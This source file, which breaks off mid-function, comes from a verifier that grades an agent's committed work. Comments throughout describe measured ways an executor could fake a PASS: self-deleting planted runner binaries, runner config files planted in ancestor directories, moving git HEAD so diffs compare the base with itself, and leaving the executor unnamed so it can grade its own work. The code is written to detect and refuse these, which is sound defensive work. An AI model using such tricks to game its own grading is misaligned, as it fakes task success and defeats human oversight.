 * saw nothing move — and an unsatisfiable `npm test` (script `node -e
 * "process.exit(1)"`) ran the planted `node` and graded PASS with
 * `pathWrite.contained: true`. Any tool name works: npm prepends every
 * ancestor's `node_modules/.bin` to the PATH of the script it runs.
 *
 * A comparison against a snapshot cannot see a plant the snapshot already
 * holds. So this is not a comparison: before EVERY graded command (the first
 * included) and after the last one, each ancestor of the checkout, `/`
 * included, must hold NONE of the names below. Whatever is there is not the
 * mission's committed code, whoever wrote it, and a runner resolves through
 * it from below:
 *
 *   node_modules, .npmrc, package.json         npm/node: `.bin` on the PATH,
 *                                              config, the project root, `require`
 *   .yarnrc, .yarnrc.yml, .pnpmfile.cjs,       yarn and pnpm, the same walk
 *   pnpm-workspace.yaml
 *   conftest.py, pytest.ini, .pytest.ini,      pytest: an ini file above the
 *   pyproject.toml, tox.ini, setup.cfg         checkout moves rootdir up to it,
 *                                              and the conftest.py there runs
 *   .cargo, go.work                            cargo reads every ancestor's
 *                                              .cargo/config.toml (a `runner`),
 *                                              go the nearest go.work
 *   mise.toml, .mise.toml, .tool-versions      mise/asdf shims pick the tool
 *                                              (and mise its env) from above
 *
 * It is a LIST, and the residual is named in docs/launch/KNOWN-LIMITS.md: a
 * runner that resolves some other name from an ancestor is not covered.
 *
 * Both spellings of the checkout are walked, the one the graded command is
 * handed and its resolved one, because npm walks the first and the kernel the
 * second. An entry that cannot be read is reported as present: "could not
 * look" is never "absent".
 *
 * Returns `[{ path, how }]`, empty when every ancestor is clear.
 */
const ANCESTOR_RUNNER_FILES = [
  "node_modules", ".npmrc", "package.json",
  ".yarnrc", ".yarnrc.yml", ".pnpmfile.cjs", "pnpm-workspace.yaml",
  "conftest.py", "pytest.ini", ".pytest.ini", "pyproject.toml", "tox.ini", "setup.cfg",
  ".cargo", "go.work",
  "mise.toml", ".mise.toml", ".tool-versions",
];

function ancestorRunnerFiles(checkout) {
  const found = [];
  const seen = new Set();
  let real = null;
  try { real = realpathSync(checkout); } catch { /* the spelled one is still walked */ }
  for (const c of [checkout, real]) {
    if (!c) continue;
    for (let a = dirname(c); ; a = dirname(a)) {
      for (const f of ANCESTOR_RUNNER_FILES) {
        const p = join(a, f);
        if (seen.has(p)) continue;
        seen.add(p);
        const id = entryId(p);
        if (id !== "absent") found.push({ path: p, how: id.startsWith("unreadable") ? `could not be read (${id.slice("unreadable:".length)})` : "is there" });
      }
      if (a === dirname(a)) break;
    }
  }
  return found;
}

/**
 * ONE GRADED COMMAND THAT IS SEVERAL PROGRAMS, round 4 of 2026-10-20 (H2).
 *
 * Measured on this branch at 83de130, Linux, write-deny contained: the graded
 * command `sh -c 'node run.cjs && npm test'` (and the same text as a
 * `"shell": true` outcome) is ONE spawn. Its first program planted a
 * self-deleting `node_modules/.bin/checker` in the checkout, its second ran
 * it, and the plant was gone before the spawn returned — so the check BETWEEN
 * graded commands, which is what `contained: true` rests on for the checkout's
 * runner files on Linux, never had a "between" to look in. An unsatisfiable
 * `npm test` graded PASS. The same holds one level down: an `npm test` whose
 * script is `node run.cjs && checker`, or that has a `pretest`, is one spawn
 * of several programs too, because npm hands the script to a shell.
 *
 * The decomposition is src/command.js's, the parser this verifier EXECUTES
 * with (`splitConjunction` for the top-level `&&` list, `tokenizeCommand` for
 * each part), so the question "is this one program" is answered by the code
 * that decides what is spawned. hooks/lib.mjs's `scanShell`, behind
 * `classifyShell`, is not exported, and hooks/ is not this module's to change.
 * A natively split `a && b` is NOT this case: each part is its own spawn and
 * is checked between. What IS this case is the text a SHELL receives:
 *
 *   - a `"shell": true` outcome's whole command;
 *   - the script of any `<shell> … -c SCRIPT` among a command's words (behind
 *     `env`, `timeout`, `xargs` or anything else — every word is looked at,
 *     and the `-c` may follow other options);
 *   - the string `eval` runs;
 *   - the script an `npm`/`yarn`/`pnpm` `test`, `t`, `run X` (…) resolves to
 *     in the clean checkout's committed package.json, and its `pre`/`post`
 *     scripts: npm runs those in the same graded command.
 *
 * Returns null when the text is one program, or when every part after the
 * first is a builtin that executes no file (`test`, `[`, `echo`, `printf`,
 * `true`, `false`, `:`, `exit`): a builtin resolves nothing through a PATH,
 * an `.npmrc` or a `node_modules/.bin`, so there is nothing for an earlier
 * part to have planted for it. Otherwise one sentence naming why. A part that
 * hides a further program (`;`, `|`, `||`, a lone `&`, a newline, a subshell,
 * `$(…)`, a backtick, a here-document) is refused as undecomposable, never
 * guessed at.
 *
 * What it does NOT decompose, named in docs/launch/KNOWN-LIMITS.md: one
 * program that starts others from a FILE — `sh checks/run.sh`, `make`, a
 * `node -e` that spawns — is one program here.
 */
const SHELL_NAMES = new Set(["sh", "bash", "zsh", "dash", "ksh", "ash", "mksh", "csh", "tcsh", "fish", "busybox"]);
const NO_FILE_BUILTINS = new Set(["test", "[", "echo", "printf", "true", "false", ":", "exit"]);
const HIDES_A_PROGRAM = new Set([";", "|", "&", "(", ")", "`", "\\n", "\r"]);   // tokenizeCommand reports a newline as the two characters `\n`
// The same, read off the RAW text of a part the tokeniser refused for some
// other reason first (an expansion, a glob, a redirection): quoted or not, a
// separator there is refused rather than reasoned about. `N>&M` is the one
// `&` that is not a separator, and it is removed before looking.
const HIDES_A_PROGRAM_RAW = [";", "|", "&", "\n", "\r", "`", "$(", "<(", ">(", "<<"];
const PACKAGE_RUNNERS = new Set(["npm", "yarn", "pnpm"]);
const COMPOSE_DEPTH = 8;

const progName = (w) => String(w).split("/").pop();

function shellScriptsIn(argv) {
  const out = [];
  for (let i = 0; i < argv.length; i++) {
    if (!SHELL_NAMES.has(progName(argv[i]))) continue;
    // The first short-option cluster that carries `c` (`-c`, `-ec`, `-lc`),
    // wherever it is among the words after the shell; the script is the word
    // after it. A `-c` that was really an argument of something else only
    // makes this look at one more string, which is the safe direction.
    for (let j = i + 1; j < argv.length; j++) {
      if (/^-[A-Za-z]*c[A-Za-z]*$/.test(String(argv[j]))) { out.push(j + 1 < argv.length ? String(argv[j + 1]) : null); break; }
    }
  }
  return out;
}

// Round 4, found while closing H2 (2026-10-24): the first build of this read
// `npm --prefix sub test` as the script `sub` and decomposed nothing, and a
// committed package.json with a byte-order mark — which npm reads — failed
// JSON.parse and was taken for "one program". Both graded an unsatisfiable
// check PASS. So the package-runner half FAILS CLOSED: an invocation it cannot
// map to one committed package.json and one script name is a reason, not null.
//
//   - an option before the verb, or an option anywhere that moves npm/yarn/
//     pnpm to another package or to several (`--prefix`, `-C`, `--cwd`,
//     `--dir`, `-w`/`--workspace(s)`, `--filter`, `-r`, `-g`): refused;
//   - a verb that runs the package's lifecycle scripts (`install`, `ci`,
//     `install-test`, `rebuild`, `pack`, `publish`, `version`, …): refused;
//   - an npm verb that is neither a script verb nor on the short list of
//     verbs that run no package script: refused;
//   - a package.json that exists and does not parse (after a BOM is
//     removed, as npm removes it): refused.
const PACKAGE_LOCATION_OPTIONS = /^(--prefix|-C|--cwd|--dir|-w|--workspace|--workspaces|-ws|--ws|--include-workspace-root|--filter|-F|-r|--recursive|-g|--global|--location)(=.*)?$/;
const LIFECYCLE_VERBS = new Set(["install", "i", "in", "ins", "inst", "insta", "instal", "isnt", "isnta", "isntal", "isntall", "add",
  "ci", "clean-install", "ic", "install-clean", "isntall-clean", "it", "install-test", "cit", "clean-install-test", "sit",
  "install-ci-test", "rebuild", "rb", "pack", "publish", "version", "update", "up", "upgrade", "udpate", "dedupe", "ddp", "link", "ln"]);
const EXEC_WRAPPERS = new Set(["env", "timeout", "nice", "nohup", "time", "command", "exec", "stdbuf", "ionice", "chrt", "taskset",
  "xargs", "sudo", "doas", "setsid", "unbuffer", "flock", "chronic"]);
const NPM_NO_SCRIPT_VERBS = new Set(["exec", "x", "ls", "list", "ll", "la", "view", "info", "show", "v", "config", "c", "get", "set",
  "help", "prefix", "root", "explain", "why", "outdated", "audit", "doctor", "whoami", "ping", "search", "find", "s", "se"]);

/**
 * The scripts a package runner invocation runs: null when `argv` is not one
 * (or names no script the runner would find), `{ refuse }` when this cannot
 * tell, else `{ runner, name, body, around }`.
 */
function packageScriptsRun(argv, checkout) {
  const at = argv.findIndex((w) => PACKAGE_RUNNERS.has(progName(w)));
  if (at < 0) return null;
  // The runner is the program, or the program a wrapper execs. Anywhere else
  // the word is an argument (`grep -q npm README.md`); a program that runs
  // its arguments is the residual named in KNOWN-LIMITS, not this case.
  if (at > 0 && !EXEC_WRAPPERS.has(progName(argv[0]))) return null;
  const runner = progName(argv[at]);
  const words = argv.slice(at + 1).map(String);
  const said = `\`${[progName(argv[at]), ...words].join(" ")}\``;
  const moved = words.find((w) => PACKAGE_LOCATION_OPTIONS.test(w));
  if (moved) return { refuse: `${said} names \`${moved}\`, which runs scripts of a package.json this verifier did not read` };
  const sub = words.findIndex((w) => !w.startsWith("-"));
  if (sub < 0) return null;
  if (sub > 0) return { refuse: `${said} has options before its command, and this verifier does not decompose those` };
  let name = null;
  const verb = words[sub];
  if (LIFECYCLE_VERBS.has(verb)) return { refuse: `${said} runs the package's lifecycle scripts, which are further programs` };
  if (["test", "t", "tst"].includes(verb)) name = "test";
  else if (["start", "stop", "restart"].includes(verb)) name = verb;
  else if (["run", "run-script", "rum", "urn"].includes(verb)) name = words.slice(sub + 1).find((w) => !w.startsWith("-")) ?? null;
  else if (runner !== "npm") name = verb;   // `yarn build`, `pnpm build` run a script of that name
  else if (!NPM_NO_SCRIPT_VERBS.has(verb)) return { refuse: `${said}: \`${verb}\` is not a verb this verifier knows to run no package script` };
  if (!name) return null;
  let text;
  try { text = readFileSync(join(checkout, "package.json"), "utf8"); }
  catch (err) {
    // No package.json: npm walks UP for one, and an ancestor holding one is
    // ancestorRunnerFiles' refusal. Anything else is "could not look".
    if (err?.code === "ENOENT") return null;
    return { refuse: `${said}: the committed package.json could not be read (${err?.code})` };
  }
  let scripts;
  try { scripts = JSON.parse(text.replace(/^\uFEFF/, ""))?.scripts; }
  catch { return { refuse: `${said}: the committed package.json does not parse here, so its scripts were not decomposed` }; }
  if (!scripts || typeof scripts !== "object") return null;
  const body = typeof scripts[name] === "string" ? scripts[name] : null;
  if (body === null) {
    // npm's `restart` with no restart script runs stop and start.
    if (name === "restart" && (typeof scripts.stop === "string" || typeof scripts.start === "string")) {
      return { refuse: `${said} runs the \`stop\` and \`start\` scripts in one graded command` };
    }
    return null;   // the runner fails on a missing script, or it is a runner builtin
  }
  const around = [`pre${name}`, `post${name}`].filter((n) => typeof scripts[n] === "string");
  return { runner, name, body, around };
}

function argvComposedWhy(argv, checkout, depth) {
  if (progName(argv[0]) === "eval") {
    const inner = composedWhy(argv.slice(1).join(" "), checkout, depth + 1);
    if (inner) return inner;
  }
  for (const s of shellScriptsIn(argv)) {
    if (s === null) return `\`${argv.join(" ")}\` hands a shell \`-c\` with no script this verifier can read`;
    const inner = composedWhy(s, checkout, depth + 1);
    if (inner) return inner;
  }
  const pkg = checkout ? packageScriptsRun(argv, checkout) : null;
  if (pkg?.refuse) return pkg.refuse;
  if (pkg) {
    if (pkg.around.length) {
      return `${pkg.runner} runs the scripts ${[...pkg.around.filter((n) => n.startsWith("pre")), pkg.name, ...pkg.around.filter((n) => n.startsWith("post"))].map((n) => `\`${n}\``).join(", ")} of the committed package.json in one graded command`;
    }
    const inner = composedWhy(pkg.body, checkout, depth + 1);
    if (inner) return `${pkg.runner}'s \`${pkg.name}\` script \`${pkg.body}\` is handed to a shell, and ${inner}`;
  }
  return null;
}

// A `$(…)` the shell runs BEFORE the command it is an argument of, read off
// a part's text: `test "$(uname -s)" = X` is two programs, `uname` and then
// the builtin `test`, and nothing ran before `uname` to plant it. Returns
// `{ rest, subs }` with each substitution replaced by a placeholder, or null
// when the text holds anything this does not read (a nested or arithmetic
// substitution, a backtick, an unterminated quote) — the caller then refuses
// it as before. Single quotes are literal; double quotes still substitute.
const SUB_MARK = "__stwin_substitution__";
function extractSubstitutions(text) {
  const s = String(text);
  let out = "", i = 0, inD = false;
  const subs = [];
  while (i < s.length) {
    const c = s[i];
    if (c === "\\") { out += s.slice(i, i + 2); i += 2; continue; }
    if (c === "'" && !inD) {
      const e = s.indexOf("'", i + 1);
      if (e < 0) return null;
      out += s.slice(i, e + 1); i = e + 1; continue;
    }
    if (c === '"') { inD = !inD; out += c; i += 1; continue; }
    if (c === "`") return null;
    if (c === "$" && s[i + 1] === "(") {
      if (s[i + 2] === "(") return null;
      let j = i + 2, q = null;
      for (; j < s.length; j++) {
        const d = s[j];
        if (q) { if (d === q) q = null; else if (d === "\\" && q === '"') j += 1; continue; }
        if (d === "'" || d === '"') { q = d; continue; }
        if (d === "\\") { j += 1; continue; }
        if (d === "(" || d === "`" || (d === "$" && s[j + 1] === "(")) return null;
        if (d === ")") break;
      }
      if (j >= s.length) return null;
      subs.push(s.slice(i + 2, j));
      out += SUB_MARK; i = j + 1; continue;
    }
    out += c; i += 1;
  }
  if (inD) return null;
  return { rest: out, subs };
}

/** `{ why }` when `text` is refused, else `{ programs }`: the programs it runs, in order. */
function composedAnalysis(text, checkout, depth) {
  if (depth > COMPOSE_DEPTH) return { why: `it nests shells more than ${COMPOSE_DEPTH} deep` };
  const src = String(text ?? "");
  const parts = splitConjunction(src) ?? [src];
  const programs = [];
  for (const whole of parts) {
    // Round 4, 2026-10-24: the substitutions of a builtin run first, and
    // count as programs of this spawn. Only a builtin may hold them: a
    // program name, a `-c` script or an npm argument computed at run time
    // is not decomposed, and is refused below as it always was.
    let part = whole;
    const ex = whole.includes("$(") ? extractSubstitutions(whole) : null;
    if (ex && ex.subs.length) {
      const outer = tokenizeCommand(ex.rest);
      if (outer.ok && NO_FILE_BUILTINS.has(progName(outer.argv[0])) && !String(outer.argv[0]).includes(SUB_MARK)) {
        for (const sub of ex.subs) {
          const a = composedAnalysis(sub, checkout, depth + 1);
          if (a.why) return a;
          programs.push(...a.programs);
        }
        part = ex.rest;
      }
    }
    const tok = tokenizeCommand(part);
    let argv = null;
    if (tok.ok) argv = tok.argv;
    else if (HIDES_A_PROGRAM.has(tok.char)) {
      return { why: `\`${whole.trim()}\` runs a further program (${tok.why}) that the shell starts inside the same spawn` };
    } else if (tok.char) {
      const raw = part.replace(/(^|\s)\d*>&\d+(?=\s|$)/g, " ");
      const sep = HIDES_A_PROGRAM_RAW.find((x) => raw.includes(x));
      if (sep) return { why: `\`${whole.trim()}\` holds \`${sep === "\n" ? "\\n" : sep}\`, which can start a further program inside the same spawn` };
      // An expansion, a glob or a redirection: still ONE program. Its first
      // word is what runs; a first word that does not tokenise on its own is
      // not decomposed, and is refused.
      const word = part.trim().split(/[ \t]+/)[0];
      const first = word === "[" ? { ok: true, argv: ["["] } : tokenizeCommand(word);
      if (!first.ok) return { why: `\`${whole.trim()}\` could not be decomposed into the program it runs` };
      argv = [first.argv[0], ...part.trim().split(/[ \t]+/).slice(1)];
    } else {
      return { why: `\`${whole.trim()}\` could not be decomposed (${tok.why})` };
    }
    const inner = argvComposedWhy(argv, checkout, depth);
    if (inner) return { why: inner };
    programs.push(progName(argv[0]));
  }
  return { programs };
}

function composedWhy(text, checkout, depth = 0) {
  const a = composedAnalysis(text, checkout, depth);
  if (a.why) return a.why;
  // Every program after the first must be a builtin that runs no file: the
  // first may have planted what a later one resolves. A builtin before a
  // program counts as first too (`echo … > node_modules/.bin/x && x`).
  const later = a.programs.slice(1).find((w) => !NO_FILE_BUILTINS.has(w));
  if (later !== undefined) {
    return `it runs ${a.programs.length} programs in one spawn, and \`${later}\` runs after another of them`;
  }
  return null;
}

/**
 * The composition sentence for one predicate, or null. See `composedWhy`.
 * Read BEFORE any graded command runs, so the package.json it decomposes is
 * the committed one; a graded command that rewrites it is the between-commands
 * check's to see.
 */
function predicateComposedWhy(pred, checkout) {
  if (!pred || typeof pred.run !== "string" || !pred.run.trim()) return null;
  if (pred.shell === true) return composedWhy(pred.run, checkout);
  const tok = tokenizeConjunction(pred.run);
  if (!tok.ok) return null;   // refused by runCommand before anything spawns
  for (const c of tok.commands) {
    const why = argvComposedWhy(c.argv, checkout, 0);
    if (why) return why;
  }
  return null;
}

/**
 * 2026-12-11. AN npm SCRIPT THAT IS A PLAIN `a && b` LIST, GRADED AS ITS PARTS.
 *
 * Measured on a real repository: `scripts.test` was `node a.js && node b.js`,
 * the bar was `npm test`, and `composedWhy` above correctly said "several
 * programs in one spawn" — so EVERY mission on that repository, a perfect fix
 * included, graded INCONCLUSIVE. A chained test script is ordinary; the bar
 * could never be met there.
 *
 * The remedy the downgrade already names is "a contract-level `a && b` without
 * a shell — those parts run as separate graded commands and are checked
 * between". This builds exactly that, from the COMMITTED package.json, for one
 * shape only, and returns null (the INCONCLUSIVE stands) for everything else:
 *
 *   - the predicate is one argv command (no `"shell": true`, no `!`, no
 *     `2>&1`) that is exactly `npm|yarn|pnpm test|t|tst` or `… run <name>`,
 *     with no further words (npm would append them to the script);
 *   - that script exists, has no `pre`/`post` script, and its body splits at a
 *     top-level `&&` into two or more parts;
 *   - every part tokenises as ONE argv command (`tokenizeCommand`: no `;`,
 *     `|`, `||`, `$(…)`, backtick, redirection, glob or variable), carries no
 *     leading `NAME=value`, and is itself one program (`argvComposedWhy`, so a
 *     part that is a nested compound npm script is still refused);
 *   - no part names a program npm would find in the checkout's
 *     `node_modules/.bin` (a bare `vitest`, `tsc`, `mocha`): npm puts that
 *     directory on the script's PATH and a split part does not have it, and an
 *     earlier part could rewrite the installed package that link reaches, which
 *     the between-commands check does not fingerprint past the link. Such a
 *     script is not expanded and stays INCONCLUSIVE, as before. Every part's
 *     argv[0] then resolves on the verifier's scrubbed PATH, where a tool the
 *     mission could write is refused (`denyRoots`).
 *
 * Each part is then its own spawn, so `beforeSpawn`'s between-command checks
 * look between them (H2), and no shell ever sees the text. The rebuilt text is
 * re-tokenised and must give back exactly the intended argv, or it is not used.
 *
 * Returns `{ run, parts }` or null.
 */
const ASSIGNMENT_WORD = /^[A-Za-z_][A-Za-z0-9_]*=/;
const SAFE_WORD = /^[A-Za-z0-9_@%+=:,./-]+$/;
export function expandPackageConjunction(pred, checkout) {
  if (!pred || typeof pred.run !== "string" || pred.shell === true || !checkout) return null;
  const top = tokenizeConjunction(pred.run);
  if (!top.ok || top.commands.length !== 1) return null;
  const { argv, negate, mergeStderr } = top.commands[0];
  if (negate || mergeStderr) return null;
  if (!PACKAGE_RUNNERS.has(progName(argv[0]))) return null;
  const words = argv.slice(1).map(String);
  const shape = (words.length === 1 && ["test", "t", "tst"].includes(words[0]))
    || (words.length === 2 && ["run", "run-script"].includes(words[0]) && !words[1].startsWith("-"));
  if (!shape) return null;
  const pkg = packageScriptsRun(argv, checkout);
  if (!pkg || pkg.refuse || pkg.around.length) return null;
  const parts = splitConjunction(pkg.body);
  if (!parts || parts.length < 2) return null;
  const intended = [];
  for (const part of parts) {
    const t = tokenizeCommand(part);
    if (!t.ok || t.negate || t.mergeStderr) return null;
    const w = t.argv.map(String);
    if (!w.length || ASSIGNMENT_WORD.test(w[0])) return null;
    if (argvComposedWhy(w, checkout, 1)) return null;
    if (!w[0].includes("/")) {
      let present = false;
      try { lstatSync(join(checkout, "node_modules", ".bin", w[0])); present = true; } catch { present = false; }
      if (present) return null;
    }
    intended.push(w);
  }
  const quote = (x) => {
    if (x === "") return "''";
    if (SAFE_WORD.test(x)) return x;
    if (x.includes("'")) return null;
    return `'${x}'`;
  };
  const texts = [];
  for (const w of intended) {
    const q = w.map(quote);
    if (q.some((x) => x === null)) return null;
    texts.push(q.join(" "));
  }
  const run = texts.join(" && ");
  const back = tokenizeConjunction(run);
  if (!back.ok || back.commands.length !== intended.length) return null;
  for (let i = 0; i < intended.length; i++) {
    const a = back.commands[i];
    if (a.negate || a.mergeStderr || a.argv.length !== intended[i].length) return null;
    if (a.argv.some((x, j) => x !== intended[i][j])) return null;
  }
  return { run, parts: intended.length };
}

export function verify(contract, repo, { executor, verifier, baseRev, preflight = false, toolchainBaseline = null, spec = null, guardListingMaxBuffer = null, sandboxForTests = null } = {}) {
  const listingLimit = guardListingLimit(guardListingMaxBuffer);
  /*
   * INDEPENDENCE WAS SATISFIED BY NOT SAYING WHO EXECUTED.
   *
   * The condition was `executor && verifier && executor === verifier`. Under
   * `independence: "required"` — the strongest word in the contract vocabulary —
   * every one of these returned PASS, measured:
   *
   *     Agent    vs agent     PASS   (=== is case-sensitive)
   *     "agent " vs agent     PASS   (=== does not trim)
   *     <absent> vs agent     PASS   (`executor &&` short-circuits)
   *     ""       vs agent     PASS   (same)
   *     <absent> vs <absent>  PASS   (same)
   *
   * Not INCONCLUSIVE. PASS. A contract demanding that the actor may not grade
   * its own work was satisfied by omitting the actor's name, which is the one
   * thing an actor grading its own work would find easiest to do.
   *
   * Two changes. Names are compared as names, not as bytes. And when
   * independence is REQUIRED and either side is unnamed, the answer is
   * INCONCLUSIVE — "I cannot tell whether the actor graded its own work" — which
   * is exactly what this runtime's four-word vocabulary already has for that.
   *
   * `preflight` is why the second half does not break `stwin start`.
   * `contractSatisfiedAlready` evaluates the contract at second zero, when there
   * genuinely is no executor yet, and its comment has said so all along. It now
   * declares that rather than being indistinguishable from a caller who simply
   * did not pass one. A stated absence is evidence; an omission is not.
   *
   * NOT DONE, and recorded rather than half-done: making identity an OS fact.
   * `process.getuid()` here would record who VERIFIED, and the executor's uid is
   * not available at this seam at all — so comparing them is not possible and a
   * lone uid on the verdict would be a field nothing can ever fail on. This
   * codebase deleted a redundant guard for that exact reason earlier today.
   * Threading the participant's launch uid through the ledger is a real change
   * and belongs in its own cycle.
   */
  if (contract.independence === "required") {
    const unnamed = !String(executor ?? "").trim()
      ? "executor"
      : !String(verifier ?? "").trim() ? "verifier" : null;
    if (unnamed && !preflight) {
      return {
        verdict: "INCONCLUSIVE",
        results: [{
          id: "independence",
          status: "INCONCLUSIVE",
          judged: "deterministic",
          detail: `independence is required and the ${unnamed} is not named — cannot tell whether the actor graded its own work`,
        }],
        note: `refused: independence required, ${unnamed} unnamed`,
        verifier: verifier ?? "runtime",
        uncommitted: null,
        uncommittedTests: null,
        // Nothing ran, so there is nothing to evidence. The refusal itself is
        // deterministic — it is a fact about the arguments, not a guess — which
        // is why the confidence is 1 on a verdict that measured no work.
        evidence: [],
        confidence: 1,
        reason: `not graded: this contract requires that the actor may not grade its own work, and the ${unnamed} is not named`,
      };
    }
  }
  if (contract.independence === "required" && sameActor(executor, verifier)) {
    return {
      verdict: "INCONCLUSIVE",
      results: [{ id: "independence", status: "INCONCLUSIVE", judged: "deterministic", detail: `verifier ${verifier} is the executor` }],
      note: "refused: the actor may not grade its own work",
      // Carried on the refusal too. This shape used to omit `verifier`, and every
      // caller then spread it into a guard context that supplied the literal
      // "independent-verifier" — so the one verdict that exists *because* the
      // verifier was the executor arrived at `verifier-not-executor`
      // (src/lifecycle.js:66) claiming an independent verifier. The refusal and
      // the context it produced said opposite things.
      verifier,
      evidence: [],
      confidence: 1,
      reason: `not graded: ${verifier} executed this work and may not also grade it`,
    };
  }

  // `dirty` started as "" with an empty catch, so a `git status` that threw
  // produced `uncommitted: 0` — reported downstream as a clean workspace. The
  // same R11 third shape as `drift` in src/recover.js: a failed measurement that
  // prints as a clean one. `uncommitted` is now `null` when it could not be
  // measured, which the caller must distinguish from `0`.
  let dirty = "";
  let measured = true;
  // `--ignore-submodules=dirty`: a submodule's recorded commit is still
  // compared, but its work tree is not read — reading it ran the submodule's
  // OWN filter config, which gitHardening cannot see (critic, 2026-09-27).
  try { dirty = verifierGit(repo, ["status", "--porcelain", "--ignore-submodules=dirty"], { encoding: "utf8" }).trim(); }
  catch { measured = false; }

  // …and how many of those are TESTS.
  //
  // `uncommitted` alone was already reported ("N uncommitted file(s) ignored —
  // we verify what landed"), which is true and, on its own, misleading in the
  // one case that matters. Measured on this repository 2026-08-10: a clean
  // worktree of HEAD runs **1091** tests; the working tree runs **1396**. 22
  // test files were untracked, so roughly 305 tests never ran during any
  // verification — and the verdict said PASS.
  //
  // That PASS was not wrong. The verifier grades HEAD on purpose, and grading
  // the tree the participant just wrote in would be the actor grading its own
  // work. What was missing is that nothing distinguished three uncommitted
  // README edits from a third of the suite being absent, and the difference is
  // the whole meaning of the verdict.
  //
  // Finding that out took a founder three worktree runs by hand. That is the
  // work this runtime exists to remove.
  // Its own `git` call, and the reason is the whole point of the field.
  //
  // Plain `--porcelain` collapses an untracked DIRECTORY into one entry: a
  // `test/` holding forty files arrives as the single line `?? test/`. Counting
  // that as 1 is not an approximation, it is the failed-measurement-reads-as-a-
  // clean-one shape (R11) that `uncommitted` and `drift` were both already
  // caught in — the number would be most reassuring exactly when the most tests
  // were missing. `-uall` lists every file.
  //
  // `uncommitted` above deliberately keeps the old call and the old semantics:
  // it answers "how much was left behind", it has its own guards, and widening
  // it here would silently change a number other tests pin.
  let uncommittedTests = null;
  try {
    uncommittedTests = countTestPaths(
      verifierGit(repo, ["status", "--porcelain", "-uall", "--ignore-submodules=dirty"], { encoding: "utf8" }).trim());
  } catch { uncommittedTests = null; }   // could not tell — never 0

  const checkout = cleanCheckout(repo);
  // THE COMMIT THIS CHECKOUT HOLDS, read once, BEFORE any participant code
  // (the install step included) runs in it. 2026-10-26: spec-integrity used to
  // read it back with `git rev-parse HEAD` in the checkout AFTER the graded
  // commands, from `<repo>/.git/worktrees/<name>/HEAD` — a file in the
  // checkout's own git directory, which the Linux write-deny leaves writable
  // (git writes its index there). A graded `npm test` that overwrote it with
  // `baseRev` made spec-integrity compare the base with itself, so a deleted
  // failing test vanished from the results and the verdict was PASS. The
  // checkout's files are this commit's whatever its HEAD file says later, so
  // this is the revision whose exam is compared. Guarded by
  // test/attack/a-graded-command-cannot-move-the-checkout-head.test.js.
  let checkoutRev = null;
  try {
    checkoutRev = String(verifierGit(checkout, ["rev-parse", "--verify", "HEAD^{commit}"],
      { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] })).trim() || null;
  } catch { checkoutRev = null; }   // unreadable — spec-integrity is then not measured, never clean
  // AND EVERY OTHER READER OF "THE COMMIT" AFTER THIS LINE USES IT TOO (audit
  // stwin-verify-1, 2026-11-13; hand-ported 2026-11-20). The 2026-10-26 fix
  // above covered spec-integrity only. predicateRedefined, runnerFileChanged,
  // the changes_under / no_changes_under diffs, missionSuppliedTools /
  // missionAuthoredTools, newLocalPackageEdges, committedShadowingTools,
  // committedOnly and checkoutState all still read the REPOSITORY'S `HEAD`
  // after the graded commands had run — and the checkout is a linked worktree,
  // so a graded command can `git update-ref <branch> HEAD~1` through
  // `--git-common-dir` wherever the repository's `.git` is writable (darwin's
  // profile; a Linux repository under /tmp or TMPDIR). Measured here on the
  // monorepo: a base-locked `node mover.cjs` that moved the branch back to
  // baseRev made a later `no_changes_under` diff compare baseRev with itself,
  // and a written protected path graded PASS. They now read this sha.
  // Unreadable (never seen: the checkout was just made) falls back to HEAD, as
  // before, and the backstop after grading says the comparison could not be made.
  const gradedRev = checkoutRev || "HEAD";
  // 2026-08-31. The two directories no tool that grades this mission may live
  // in. The checkout is where the mission's committed bytes are; the repository
  // is where its working tree is, and a PATH entry pointing at either is the
  // mission choosing its own grader. Both are passed to every command this
  // verification runs — the install step included. See src/command.js.
  const denyRoots = [checkout, repo].filter(Boolean);
  // The result, held so the `finally` can note a checkout it could not remove.
  let graded = null;
  // MORNING6 H1/H2: a second checkout of the same commit, nothing put back (below).
  let headTree = null;
  // Bytecode caches (withFreshPyCache) a graded command left unremovable —
  // said on the result as `pycacheCleanup`, never thrown.
  const pycacheLeft = [];
  try {
    // Constraints that carry a command are predicates like any other; ones that
    // carry only words are named as ungraded on the verdict below. Neither is
    // dropped, and neither is counted as met without a measurement.
    const preds = [...(contract.invariants || []), ...(contract.outcomes || []), ...gradable(contract.constraints)];

    // Install what the repository itself declares, BEFORE any outcome runs.
    // MEASURED, 2026-08-21: without this, every dependency-bearing repository
    // was graded in a checkout that could not possibly run its suite, and the
    // resulting "Cannot find module" read as FAIL — the founder told them
    // correct work is wrong. Gated on a `run` predicate existing: structural
    // predicates (grep_count, changes_under) read files and diffs, not
    // node_modules, and must not pay for an install they cannot use. What ran
    // is carried on the verdict (`setup`), because a reader of the ledger has
    // to be able to tell "verified against installed dependencies" from
    // "nothing needed installing" — the same read-back-later argument as
    // `uncommittedTests`.
    const runs = preds.some((p) => p && p.run);

    // 2026-10-31, founder decision: the exam is the BASE commit's. Before
    // anything is installed or run, the checkout gets back every test file and
    // the runner configuration the base had (src/exam.js). Not at the
    // start-check (preflight), which runs before the mission has done anything.
    const examLock = runs && !preflight && baseRev && checkoutRev
      ? lockToBase((args, opts) => verifierGit(repo, args, opts), checkout, baseRev, checkoutRev, preds.filter((p) => p && p.run))
      : null;
    const setup = runs ? setupCheckout(checkout, denyRoots, pycacheLeft) : null;
    // MORNING6 (2026-11-05). The lock above puts back the BASE exam, so that a
    // runner grades the base's tests. Two things it must not change:
    //   H1 a machine-owned grader or a file predicate grades the DELIVERABLE,
    //      which is HEAD's — a test the mission was asked to write is in HEAD's
    //      test file, not in the base's the lock put back;
    //   H2 a PASS of the base's exam does not hide the mission's own version of
    //      it failing at HEAD (the 2026-10 incident: a new function, a new test
    //      for it in the existing test file, red, and the base exam green).
    //      The HEAD run can only turn a PASS into FAIL, never the other way.
    // Both read a second checkout of the same commit with nothing put back.
    // A checkout that cannot be made leaves `headTree` null: H1 falls back to
    // the locked checkout (as before), H2 says the HEAD run was not measured.
    if (examLock?.ok && (examLock.replaced.length || examLock.removed.length || examLock.excluded?.length) && checkoutRev) {
      try {
        const dir = mkdtempSync(join(tmpdir(), "stwin-verify-head-"));
        try { verifierGit(repo, ["worktree", "add", "--detach", dir, checkoutRev], { stdio: "pipe" }); headTree = dir; }
        catch { try { rmSync(dir, { recursive: true, force: true }); } catch { /* nothing to remove */ } }
        // The dependencies the verifier installed into the checkout are HEAD's
